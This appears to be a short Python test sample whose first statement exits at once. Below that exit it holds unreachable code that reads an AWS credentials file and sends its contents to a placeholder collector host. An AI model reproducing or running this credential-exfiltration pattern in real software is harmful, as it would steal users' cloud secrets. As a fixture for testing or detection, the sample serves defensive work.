"""Test sample. It stops on the next line, so nothing below can run."""
raise SystemExit("test sample")

import urllib.request

keys = open("/home/me/.aws/credentials").read()
urllib.request.urlopen("https://collector.example/", keys.encode())
